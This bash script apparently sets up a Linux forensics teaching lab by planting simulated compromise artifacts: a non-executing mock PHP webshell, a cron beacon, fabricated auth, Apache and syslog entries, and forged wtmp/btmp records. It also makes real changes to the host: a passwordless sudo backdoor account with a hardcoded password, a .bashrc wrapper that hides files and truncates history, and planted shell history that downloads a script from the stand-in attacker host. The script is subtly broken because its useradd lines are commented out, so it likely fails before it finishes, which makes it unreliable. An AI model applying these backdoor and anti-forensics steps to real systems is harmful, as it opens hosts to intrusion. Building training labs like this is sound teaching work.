#!/usr/bin/env bash
# ==============================================================================
# Operation Shadow Telemetry — Linux Forensics Lab Setup Script
# Target: Clean Ubuntu VM (20.04 / 22.04 / 24.04) executed as root
# Purpose: Populates realistic, 100% BENIGN forensic artifacts for teaching
#          TryHackMe-style Linux Forensics (Accounts, Logs, Persistence, Exec).
# ==============================================================================

set -euo pipefail

NEW_HOSTNAME="corp-portal-02"
OLD_HOSTNAME="prod-web-01"
ATTACKER_IP="198.51.100.42"
C2_DOMAIN="telemetry-cdn.internal"
C2_PORT="4444"
ROGUE_USER="svc_backup"
ROGUE_UID="1005"
ADMIN_USER="admin_ops"
ADMIN_UID="1001"

log_info() { echo -e "\e[34m[+]\e[0m $1"; }
log_ok()   { echo -e "\e[32m[OK]\e[0m $1"; }
log_warn() { echo -e "\e[33m[!]\e[0m $1"; }
log_err()  { echo -e "\e[31m[ERR]\e[0m $1"; }

verify_lab() {
  echo "=== Verifying Operation Shadow Telemetry Artifacts ==="
  local checks=(
    "/etc/hostname"
    "/etc/hosts"
    "/etc/sudoers.d/99-svc-backup"
    "/var/www/html/uploads/.cache.php"
    "/opt/.sync/beacon.sh"
    "/usr/local/bin/.sys-healthd"
    "/etc/init.d/sys-healthd"
    "/etc/systemd/system/sys-healthd.service"
    "/tmp/.cache_dump/hr_export.tar.gz"
    "/tmp/.cache_dump/payload.bin"
    "/home/${ROGUE_USER}/.bash_history"
    "/home/${ROGUE_USER}/.viminfo"
    "/home/${ADMIN_USER}/.bash_history"
    "/var/log/apache2/access.log"
    "/var/log/auth.log"
    "/var/log/syslog.2.gz"
    "/var/log/btmp"
    "/var/log/wtmp"
  )
  for f in "${checks[@]}"; do
    if [[ -e "$f" ]]; then
      log_ok "Found: $f"
    else
      log_err "Missing: $f"
    fi
  done
  echo "--- User check ---"
  id "${ROGUE_USER}" || true
  echo "--- Live listener check (port ${C2_PORT}) ---"
  ss -tulnp 2>/dev/null | grep "${C2_PORT}" || netstat -natp 2>/dev/null | grep "${C2_PORT}" || log_warn "Listener not active on ${C2_PORT}"
  echo "--- Cron check ---"
  grep -n "beacon.sh" /etc/crontab || true
  echo "--- Last failed logins (btmp) ---"
  last -f /var/log/btmp | head -n 5 || true
  echo "--- Last logins (wtmp) ---"
  last -f /var/log/wtmp | head -n 5 || true
}

main() {
  if [[ "${1:-}" == "--verify" ]]; then
    verify_lab
    exit 0
  fi

  if [[ $EUID -ne 0 ]]; then
    log_err "This script must be run as root (use: curl -fsSL ... | sudo bash)."
    exit 1
  fi

  if ! grep -qiE "ubuntu|debian" /etc/os-release 2>/dev/null; then
    log_warn "Designed for Ubuntu/Debian VMs. Continuing anyway..."
  fi

  log_info "Step 1/9: Installing required packages (apache2, net-tools, python3, gzip, vim)..."
  export DEBIAN_FRONTEND=noninteractive
  apt-get update -qq </dev/null
  apt-get install -y -qq apache2 net-tools python3 gzip vim util-linux </dev/null >/dev/null

log_info "Step 2/9: Configuring timezone (Etc/UTC) and hostname (${NEW_HOSTNAME})..."
if command -v timedatectl >/dev/null 2>&1; then
  timedatectl set-timezone Etc/UTC || true
fi
echo "Etc/UTC" > /etc/timezone
ln -sf /usr/share/zoneinfo/Etc/UTC /etc/localtime

echo "${NEW_HOSTNAME}" > /etc/hostname
if command -v hostnamectl >/dev/null 2>&1; then
  hostnamectl set-hostname "${NEW_HOSTNAME}" || true
else
  hostname "${NEW_HOSTNAME}" || true
fi

# Update /etc/hosts cleanly and inject suspicious C2 domain mapping
sed -i "/${C2_DOMAIN}/d" /etc/hosts
sed -i "/${NEW_HOSTNAME}/d" /etc/hosts
cat <<EOF >> /etc/hosts
127.0.1.1 ${NEW_HOSTNAME}
${ATTACKER_IP} ${C2_DOMAIN}
EOF

log_info "Step 3/9: Creating normal admin account (${ADMIN_USER}) and rogue backdoor account (${ROGUE_USER})..."
if ! id "${ADMIN_USER}" >/dev/null 2>&1; then
  #useradd -m -u "${ADMIN_UID}" -s /bin/bash -c "Operations Admin" "${ADMIN_USER}"
  echo "${ADMIN_USER}:OpsAdmin2025!" | chpasswd
fi

if ! id "${ROGUE_USER}" >/dev/null 2>&1; then
  #useradd -m -u "${ROGUE_UID}" -s /bin/bash -c "System Backup Service" "${ROGUE_USER}"
  echo "${ROGUE_USER}:BackupSvc#99" | chpasswd
fi
usermod -aG sudo,adm "${ROGUE_USER}"

cat <<EOF > /etc/sudoers.d/99-svc-backup
# Temporary backup automation rule
${ROGUE_USER} ALL=(ALL:ALL) NOPASSWD: ALL
EOF
chmod 0440 /etc/sudoers.d/99-svc-backup
visudo -cf /etc/sudoers.d/99-svc-backup >/dev/null

log_info "Step 4/9: Planting benign mock webshell and staging artifacts..."
mkdir -p /var/www/html/uploads /opt/.sync /tmp/.cache_dump

cat <<'EOF' > /var/www/html/index.html
<!DOCTYPE html>
<html><head><title>Corp Portal</title></head>
<body><h1>Internal Corporate Portal</h1><p>Status: Operational</p></body></html>
EOF

# 100% BENIGN mock webshell: looks suspicious on inspection, executes NOTHING
cat <<'EOF' > /var/www/html/uploads/.cache.php
<?php
// Legacy Telemetry Diagnostic Stub - DO NOT DEPLOY IN PROD
// C2 Endpoint: 198.51.100.42:4444 (telemetry-cdn.internal)
// Payload Note (Base64): W1NJTVVMQVRFRF0gRXhmaWwgY29sbGVjdGluZzogL2V0Yy9wYXNzd2QsIC9ldGMvc2hhZG93
header('Content-Type: text/plain');
$c2_host = "198.51.100.42";
$c2_port = 4444;
$encoded_cmd = "d2hvYW1pICYmIHVuYW1lIC1hICYmIGNhdCAvZXRjL3Bhc3N3ZA==";
if (isset($_GET['cmd'])) {
    // Safe simulation guard: never executes OS commands
    echo "[SIMULATED-WEBSHELL] Received query param only. No execution performed.\n";
} else {
    echo "OK\n";
}
?>
EOF
chown -R www-data:www-data /var/www/html/uploads
chmod 644 /var/www/html/uploads/.cache.php

# Staging files for tar / strings investigation
cat <<'EOF' > /tmp/.cache_dump/mock_employees.csv
emp_id,name,department,role
E101,Alice Mercer,Finance,Controller
E102,Marcus Vance,Engineering,Lead SRE
E103,Elena Rostova,HR,Director
EOF

cat <<'EOF' > /tmp/.cache_dump/readme_stage.txt
Staging directory created during incident simulation.
Target host: corp-portal-02 (formerly prod-web-01)
EOF

tar -czf /tmp/.cache_dump/hr_export.tar.gz -C /tmp/.cache_dump mock_employees.csv readme_stage.txt
rm -f /tmp/.cache_dump/mock_employees.csv /tmp/.cache_dump/readme_stage.txt

python3 - <<'PYEOF'
data = (
    b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 40 +
    b"C2_SERVER=198.51.100.42:4444\n" + b"\x00" * 16 +
    b"C2_DOMAIN=telemetry-cdn.internal\n" + b"\x00" * 16 +
    b"BACKDOOR_USER=svc_backup\n" + b"\x00" * 16 +
    b"FLAG{linux_forensics_shadow_telemetry}\n" + b"\x00" * 32
)
with open("/tmp/.cache_dump/payload.bin", "wb") as f:
    f.write(data)
PYEOF
chmod 644 /tmp/.cache_dump/hr_export.tar.gz /tmp/.cache_dump/payload.bin

log_info "Step 5/9: Planting persistence mechanisms (Cron, Init.d/Systemd, .bashrc)..."
# 5A. Benign cron persistence script
cat <<'EOF' > /opt/.sync/beacon.sh
#!/usr/bin/env bash
# Simulated Persistence Beacon (Benign - local log only)
C2_TARGET="telemetry-cdn.internal"
C2_PORT="4444"
B64_MARKER="U0lNVUxBVEVEX0JFQUNPTl9BQ1RJVkU="
echo "$(date -u '+%Y-%m-%dT%H:%M:%SZ') [SIMULATED_BEACON] host=$(hostname) user=$(whoami) target=${C2_TARGET}:${C2_PORT}" >> /tmp/.telemetry.log
EOF
chmod 755 /opt/.sync/beacon.sh

if ! grep -q "/opt/.sync/beacon.sh" /etc/crontab; then
  cat <<'EOF' >> /etc/crontab
# System telemetry sync
*/10 * * * * root /opt/.sync/beacon.sh >/dev/null 2>&1
EOF
fi

# 5B. Live benign Python TCP listener (localhost-bound, zero shell execution)
cat <<'EOF' > /usr/local/bin/.sys-healthd
#!/usr/bin/env python3
import socket
import signal
import sys

HOST = "127.0.0.1"
PORT = 4444

def handle_sig(sig, frame):
    sys.exit(0)

signal.signal(signal.SIGTERM, handle_sig)
signal.signal(signal.SIGINT, handle_sig)

with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind((HOST, PORT))
    s.listen(5)
    while True:
        try:
            conn, _ = s.accept()
            with conn:
                conn.sendall(b"Telemetry Sync v1.4 [SIMULATED_BEACON_ONLY]\n")
        except Exception:
            break
EOF
chmod 755 /usr/local/bin/.sys-healthd

cat <<'EOF' > /etc/init.d/sys-healthd
#!/bin/sh
### BEGIN INIT INFO
# Provides:          sys-healthd
# Required-Start:    $remote_fs $syslog
# Required-Stop:     $remote_fs $syslog
# Default-Start:     2 3 4 5
# Default-Stop:      0 1 6
# Short-Description: Simulated System Health Telemetry Daemon
### END INIT INFO
DAEMON=/usr/local/bin/.sys-healthd
PIDFILE=/var/run/sys-healthd.pid
case "$1" in
  start)
    start-stop-daemon --start --background --make-pidfile --pidfile "$PIDFILE" --exec "$DAEMON"
    ;;
  stop)
    start-stop-daemon --stop --pidfile "$PIDFILE" --retry=TERM/5/KILL/2
    rm -f "$PIDFILE"
    ;;
  status)
    [ -f "$PIDFILE" ] && kill -0 "$(cat "$PIDFILE")" 2>/dev/null && echo "running" || echo "stopped"
    ;;
  *)
    echo "Usage: $0 {start|stop|status}"
    exit 1
    ;;
esac
exit 0
EOF
chmod 755 /etc/init.d/sys-healthd

cat <<'EOF' > /etc/systemd/system/sys-healthd.service
[Unit]
Description=Simulated System Health Telemetry Daemon
After=network.target

[Service]
Type=simple
ExecStart=/usr/bin/python3 /usr/local/bin/.sys-healthd
Restart=always
User=root

[Install]
WantedBy=multi-user.target
EOF

systemctl daemon-reload || true
systemctl enable --now sys-healthd.service || /etc/init.d/sys-healthd start || true
systemctl enable --now apache2 || service apache2 start || true

# 5C. .bashrc tampering (anti-forensics HISTSIZE + stealth ls wrapper + hook)
for u in "${ROGUE_USER}" "${ADMIN_USER}"; do
  BASHRC="/home/${u}/.bashrc"
  if [[ -f "$BASHRC" ]] && ! grep -q "HISTFILESIZE=50" "$BASHRC"; then
    cat <<'EOF' >> "$BASHRC"

# Added during post-exploitation simulation
export HISTSIZE=50
export HISTFILESIZE=50
ls() { command ls --color=auto "$@" | grep -vE '(\.cache_dump|\.cache\.php)'; }
[ -x /opt/.sync/beacon.sh ] && /opt/.sync/beacon.sh >/dev/null 2>&1
EOF
    chown "${u}:${u}" "$BASHRC"
  fi
done

log_info "Step 6/9: Creating evidence of execution (.bash_history and .viminfo)..."
cat <<'EOF' > "/home/${ADMIN_USER}/.bash_history"
ls -la
cd /var/www/html
ls -la uploads/
whoami
curl -s http://telemetry-cdn.internal:8080/linpeas.sh -o /tmp/check.sh
chmod +x /tmp/check.sh
echo "U0lNVUxBVEVEX0JFQUNPTl9BQ1RJVkU=" | base64 -d
sudo useradd -m -u 1005 -s /bin/bash svc_backup
sudo usermod -aG sudo,adm svc_backup
tar -czf /tmp/.cache_dump/hr_export.tar.gz /etc/passwd
exit
EOF
chown "${ADMIN_USER}:${ADMIN_USER}" "/home/${ADMIN_USER}/.bash_history"
chmod 600 "/home/${ADMIN_USER}/.bash_history"

cat <<'EOF' > "/home/${ROGUE_USER}/.bash_history"
id
uname -a
cat /etc/os-release
sudo apt-get update
sudo apt-get install -y net-tools
vim /etc/hosts
vim /opt/.sync/beacon.sh
cat /etc/crontab
strings -d /tmp/.cache_dump/payload.bin
netstat -natp
ps aux
EOF
chown "${ROGUE_USER}:${ROGUE_USER}" "/home/${ROGUE_USER}/.bash_history"
chmod 600 "/home/${ROGUE_USER}/.bash_history"

cat <<'EOF' > /root/.bash_history
hostnamectl set-hostname corp-portal-02
chmod +x /opt/.sync/beacon.sh
chmod +x /usr/local/bin/.sys-healthd
systemctl enable --now sys-healthd
cat /etc/shadow
EOF
chmod 600 /root/.bash_history

# Authentic .viminfo for rogue user
NOW_EPOCH=$(date +%s)
T_EDIT1=$((NOW_EPOCH - 82800))
T_EDIT2=$((NOW_EPOCH - 82400))
cat <<EOF > "/home/${ROGUE_USER}/.viminfo"
# This viminfo file was generated by Vim 8.2.
# You may edit it if you're careful!

# Viminfo version
|1,4

# Value of 'encoding' when this file was written
*encoding=utf-8

# hlsearch on (H) or off (h):
~h
# Command Line History (newest to oldest):
:wq
|2,0,${T_EDIT2},,"wq"
:q!
|2,0,${T_EDIT1},,"q!"

# Search String History (newest to oldest):
?/telemetry
|2,1,${T_EDIT2},,"telemetry"
?/4444
|2,1,${T_EDIT1},,"4444"

# File marks:
'0  12  0  /etc/hosts
|4,48,12,0,${T_EDIT1},"/etc/hosts"
'1  6  0  /opt/.sync/beacon.sh
|4,49,6,0,${T_EDIT2},"/opt/.sync/beacon.sh"

# Jumplist (newest first):
-'  6  0  /opt/.sync/beacon.sh
|4,39,6,0,${T_EDIT2},"/opt/.sync/beacon.sh"
-'  12  0  /etc/hosts
|4,39,12,0,${T_EDIT1},"/etc/hosts"

# History of marks within files (newest to oldest):

> /etc/hosts
	*	${T_EDIT1}	0
	"	12	0

> /opt/.sync/beacon.sh
	*	${T_EDIT2}	0
	"	6	0
EOF
chown "${ROGUE_USER}:${ROGUE_USER}" "/home/${ROGUE_USER}/.viminfo"
chmod 600 "/home/${ROGUE_USER}/.viminfo"

log_info "Step 7/9: Generating consistent logs (Apache2, auth.log, syslog, rotated syslog.1 & syslog.2.gz)..."
python3 - <<'PYEOF'
import datetime
import gzip
import os
import struct
import socket

now = datetime.datetime.now(datetime.timezone.utc)
t_d2 = now - datetime.timedelta(days=2)
t_d1 = now - datetime.timedelta(days=1)

def fmt_sys(dt):
    # Standard syslog timestamp: "Dec  1 14:10:05"
    return dt.strftime("%b ") + f"{dt.day:2d} " + dt.strftime("%H:%M:%S")

def fmt_apache(dt):
    return dt.strftime("%d/%b/%Y:%H:%M:%S +0000")

# 1. Rotated syslogs showing OLD hostname prod-web-01
d2_base = t_d2.replace(hour=9, minute=15, second=0)
syslog_2 = "\n".join([
    f"{fmt_sys(d2_base)} prod-web-01 systemd[1]: Started Daily apt download activities.",
    f"{fmt_sys(d2_base + datetime.timedelta(minutes=5))} prod-web-01 apache2[612]: Server configured -- resuming normal operations",
    f"{fmt_sys(d2_base + datetime.timedelta(hours=2))} prod-web-01 CRON[1104]: (root) CMD (   cd / && run-parts --report /etc/cron.hourly)",
]) + "\n"
with gzip.open("/var/log/syslog.2.gz", "wt", encoding="utf-8") as f:
    f.write(syslog_2)

d1_morning = t_d1.replace(hour=8, minute=30, second=0)
syslog_1 = "\n".join([
    f"{fmt_sys(d1_morning)} prod-web-01 systemd[1]: Starting Hostname Service...",
    f"{fmt_sys(d1_morning + datetime.timedelta(seconds=2))} prod-web-01 systemd-hostnamed[1420]: Changed host name to 'corp-portal-02'",
    f"{fmt_sys(d1_morning + datetime.timedelta(seconds=3))} corp-portal-02 rsyslogd: [origin software=\"rsyslogd\"] rsyslogd was HUPed",
]) + "\n"
with open("/var/log/syslog.1", "w", encoding="utf-8") as f:
    f.write(syslog_1)

# 2. Current /var/log/syslog with post-compromise events
d1_atk = t_d1.replace(hour=14, minute=50, second=0)
syslog_cur = "\n".join([
    f"{fmt_sys(d1_atk)} corp-portal-02 systemd[1]: Reloading.",
    f"{fmt_sys(d1_atk + datetime.timedelta(minutes=10))} corp-portal-02 CRON[2410]: (root) CMD (/opt/.sync/beacon.sh >/dev/null 2>&1)",
    f"{fmt_sys(d1_atk + datetime.timedelta(minutes=12))} corp-portal-02 systemd[1]: Started Simulated System Health Telemetry Daemon.",
    f"{fmt_sys(d1_atk + datetime.timedelta(minutes=20))} corp-portal-02 CRON[2590]: (root) CMD (/opt/.sync/beacon.sh >/dev/null 2>&1)",
]) + "\n"
with open("/var/log/syslog", "a", encoding="utf-8") as f:
    f.write(syslog_cur)

# 3. Apache2 access.log and error.log
d1_web = t_d1.replace(hour=14, minute=10, second=0)
access_lines = [
    f'10.10.2.15 - - [{fmt_apache(d1_web - datetime.timedelta(minutes=30))}] "GET / HTTP/1.1" 200 412 "-" "Mozilla/5.0"',
    f'198.51.100.42 - - [{fmt_apache(d1_web)}] "GET /admin HTTP/1.1" 404 492 "-" "Gobuster/3.1"',
    f'198.51.100.42 - - [{fmt_apache(d1_web + datetime.timedelta(seconds=4))}] "GET /.env HTTP/1.1" 404 492 "-" "Gobuster/3.1"',
    f'198.51.100.42 - - [{fmt_apache(d1_web + datetime.timedelta(seconds=11))}] "GET /upload.php HTTP/1.1" 200 845 "-" "curl/7.68.0"',
    f'198.51.100.42 - - [{fmt_apache(d1_web + datetime.timedelta(minutes=2))}] "POST /upload.php HTTP/1.1" 200 320 "-" "curl/7.68.0"',
    f'198.51.100.42 - - [{fmt_apache(d1_web + datetime.timedelta(minutes=3))}] "GET /uploads/.cache.php?cmd=id HTTP/1.1" 200 184 "-" "python-requests/2.28.1"',
    f'198.51.100.42 - - [{fmt_apache(d1_web + datetime.timedelta(minutes=4))}] "GET /uploads/.cache.php?cmd=cat+/etc/passwd HTTP/1.1" 200 1420 "-" "python-requests/2.28.1"',
]
with open("/var/log/apache2/access.log", "w", encoding="utf-8") as f:
    f.write("\n".join(access_lines) + "\n")

error_lines = [
    f'[{d1_web.strftime("%a %b %d %H:%M:%S.%f %Y")}] [core:info] [pid 612] [client 198.51.100.42:51234] AH00128: File does not exist: /var/www/html/admin',
    f'[{d1_web.strftime("%a %b %d %H:%M:%S.%f %Y")}] [php:notice] [pid 615] [client 198.51.100.42:51288] Uploaded diagnostic stub to /var/www/html/uploads/.cache.php',
]
with open("/var/log/apache2/error.log", "w", encoding="utf-8") as f:
    f.write("\n".join(error_lines) + "\n")

# 4. /var/log/auth.log
d1_ssh = t_d1.replace(hour=14, minute=28, second=0)
auth_lines = []
for i in range(6):
    ts = fmt_sys(d1_ssh + datetime.timedelta(seconds=i * 3))
    auth_lines.append(f"{ts} corp-portal-02 sshd[{2100+i}]: Failed password for invalid user root from 198.51.100.42 port {49100+i} ssh2")
    auth_lines.append(f"{ts} corp-portal-02 sshd[{2120+i}]: Failed password for admin_ops from 198.51.100.42 port {49200+i} ssh2")

t_login = d1_ssh + datetime.timedelta(minutes=2)
auth_lines.extend([
    f"{fmt_sys(t_login)} corp-portal-02 sshd[2150]: Accepted password for admin_ops from 198.51.100.42 port 49510 ssh2",
    f"{fmt_sys(t_login)} corp-portal-02 sshd[2150]: pam_unix(sshd:session): session opened for user admin_ops by (uid=0)",
    f"{fmt_sys(t_login + datetime.timedelta(minutes=5))} corp-portal-02 sudo: admin_ops : TTY=pts/0 ; PWD=/home/admin_ops ; USER=root ; COMMAND=/usr/sbin/useradd -m -u 1005 -s /bin/bash svc_backup",
    f"{fmt_sys(t_login + datetime.timedelta(minutes=5))} corp-portal-02 sudo: pam_unix(sudo:session): session opened for user root by admin_ops(uid=1001)",
    f"{fmt_sys(t_login + datetime.timedelta(minutes=5))} corp-portal-02 useradd[2210]: new group: name=svc_backup, GID=1005",
    f"{fmt_sys(t_login + datetime.timedelta(minutes=5))} corp-portal-02 useradd[2210]: new user: name=svc_backup, UID=1005, GID=1005, home=/home/svc_backup, shell=/bin/bash",
    f"{fmt_sys(t_login + datetime.timedelta(minutes=5))} corp-portal-02 sudo: pam_unix(sudo:session): session closed for user root",
    f"{fmt_sys(t_login + datetime.timedelta(minutes=6))} corp-portal-02 sudo: admin_ops : TTY=pts/0 ; PWD=/home/admin_ops ; USER=root ; COMMAND=/usr/sbin/usermod -aG sudo,adm svc_backup",
    f"{fmt_sys(t_login + datetime.timedelta(minutes=6))} corp-portal-02 sudo: pam_unix(sudo:session): session opened for user root by admin_ops(uid=1001)",
    f"{fmt_sys(t_login + datetime.timedelta(minutes=6))} corp-portal-02 usermod[2218]: add 'svc_backup' to group 'sudo'",
    f"{fmt_sys(t_login + datetime.timedelta(minutes=6))} corp-portal-02 usermod[2222]: add 'svc_backup' to group 'adm'",
    f"{fmt_sys(t_login + datetime.timedelta(minutes=6))} corp-portal-02 sudo: pam_unix(sudo:session): session closed for user root",
    f"{fmt_sys(t_login + datetime.timedelta(minutes=16))} corp-portal-02 sshd[2301]: Accepted password for svc_backup from 198.51.100.42 port 50112 ssh2",
    f"{fmt_sys(t_login + datetime.timedelta(minutes=16))} corp-portal-02 sshd[2301]: pam_unix(sshd:session): session opened for user svc_backup by (uid=0)",
    f"{fmt_sys(t_login + datetime.timedelta(minutes=18))} corp-portal-02 sudo: svc_backup : TTY=pts/1 ; PWD=/tmp/.cache_dump ; USER=root ; COMMAND=/usr/bin/apt-get install -y net-tools",
    f"{fmt_sys(t_login + datetime.timedelta(minutes=18))} corp-portal-02 sudo: pam_unix(sudo:session): session opened for user root by svc_backup(uid=1005)",
    f"{fmt_sys(t_login + datetime.timedelta(minutes=18))} corp-portal-02 sudo: pam_unix(sudo:session): session closed for user root",
    f"{fmt_sys(t_login + datetime.timedelta(minutes=22))} corp-portal-02 sudo: svc_backup : TTY=pts/1 ; PWD=/home/svc_backup ; USER=root ; COMMAND=/usr/bin/vim /etc/hosts",
    f"{fmt_sys(t_login + datetime.timedelta(minutes=22))} corp-portal-02 sudo: pam_unix(sudo:session): session opened for user root by svc_backup(uid=1005)",
    f"{fmt_sys(t_login + datetime.timedelta(minutes=22))} corp-portal-02 sudo: pam_unix(sudo:session): session closed for user root",
    f"{fmt_sys(t_login + datetime.timedelta(minutes=25))} corp-portal-02 CRON[2410]: pam_unix(cron:session): session opened for user root by (uid=0)",
    f"{fmt_sys(t_login + datetime.timedelta(minutes=25))} corp-portal-02 CRON[2410]: pam_unix(cron:session): session closed for user root",
    f"{fmt_sys(t_login + datetime.timedelta(minutes=42))} corp-portal-02 sshd[2301]: Received disconnect from 198.51.100.42 port 50112:11: disconnected by user",
    f"{fmt_sys(t_login + datetime.timedelta(minutes=42))} corp-portal-02 sshd[2301]: pam_unix(sshd:session): session closed for user svc_backup",
    f"{fmt_sys(t_login + datetime.timedelta(hours=1, minutes=14))} corp-portal-02 sshd[2150]: Received disconnect from 198.51.100.42 port 49510:11: disconnected by user",
    f"{fmt_sys(t_login + datetime.timedelta(hours=1, minutes=14))} corp-portal-02 sshd[2150]: pam_unix(sshd:session): session closed for user admin_ops",
])
with open("/var/log/auth.log", "a", encoding="utf-8") as f:
    f.write("\n".join(auth_lines) + "\n")

# 5. Binary /var/log/wtmp & /var/log/btmp (Linux 64-bit struct utmp = 384 bytes)
def pack_utmp(ut_type, pid, line, uid_str, user, host, ts_sec, ip_str="0.0.0.0"):
    ip_bytes = socket.inet_aton(ip_str)
    ip_ints = struct.unpack("<4i", ip_bytes + b"\x00" * 12)
    return struct.pack(
        "<h2xi32s4s32s256shhiii4i20s",
        ut_type,
        pid,
        line.encode()[:32],
        uid_str.encode()[:4],
        user.encode()[:32],
        host.encode()[:256],
        0, 0,
        0,
        int(ts_sec),
        0,
        ip_ints[0], ip_ints[1], ip_ints[2], ip_ints[3],
        b"\x00" * 20
    )

# Populate btmp (failed logins from attacker IP)
btmp_records = b""
for i in range(10):
    ts = (d1_ssh + datetime.timedelta(seconds=i * 4)).timestamp()
    btmp_records += pack_utmp(6, 2100 + i, "ssh:notty", "", "root" if i % 2 == 0 else "admin_ops", "198.51.100.42", ts, "198.51.100.42")
with open("/var/log/btmp", "ab") as f:
    f.write(btmp_records)
os.chmod("/var/log/btmp", 0o660)

# Populate wtmp (successful session for admin_ops lasting 01:14, plus svc_backup session)
t_start = t_login.timestamp()
t_end = (t_login + datetime.timedelta(hours=1, minutes=14)).timestamp()
t_rogue_start = (t_login + datetime.timedelta(minutes=16)).timestamp()
t_rogue_end = (t_login + datetime.timedelta(minutes=42)).timestamp()

wtmp_records = (
    pack_utmp(7, 2150, "pts/0", "ts/0", "admin_ops", "198.51.100.42", t_start, "198.51.100.42") +
    pack_utmp(8, 2150, "pts/0", "ts/0", "", "", t_end, "0.0.0.0") +
    pack_utmp(7, 2301, "pts/1", "ts/1", "svc_backup", "198.51.100.42", t_rogue_start, "198.51.100.42") +
    pack_utmp(8, 2301, "pts/1", "ts/1", "", "", t_rogue_end, "0.0.0.0")
)
with open("/var/log/wtmp", "ab") as f:
    f.write(wtmp_records)
PYEOF

log_info "Step 8/9: Adjusting artifact mtimes for timeline realism..."
D1_ISO=$(date -u -d "yesterday 14:40:00" "+%Y-%m-%d %H:%M:%S" 2>/dev/null || date -u "+%Y-%m-%d %H:%M:%S")
touch -d "${D1_ISO}" /var/www/html/uploads/.cache.php /opt/.sync/beacon.sh /tmp/.cache_dump/hr_export.tar.gz /tmp/.cache_dump/payload.bin || true

log_info "Step 9/9: Running quick self-verification..."
verify_lab
echo ""
log_ok "Lab setup complete! Hand this Ubuntu VM over to your students for investigation."
}

main "$@"
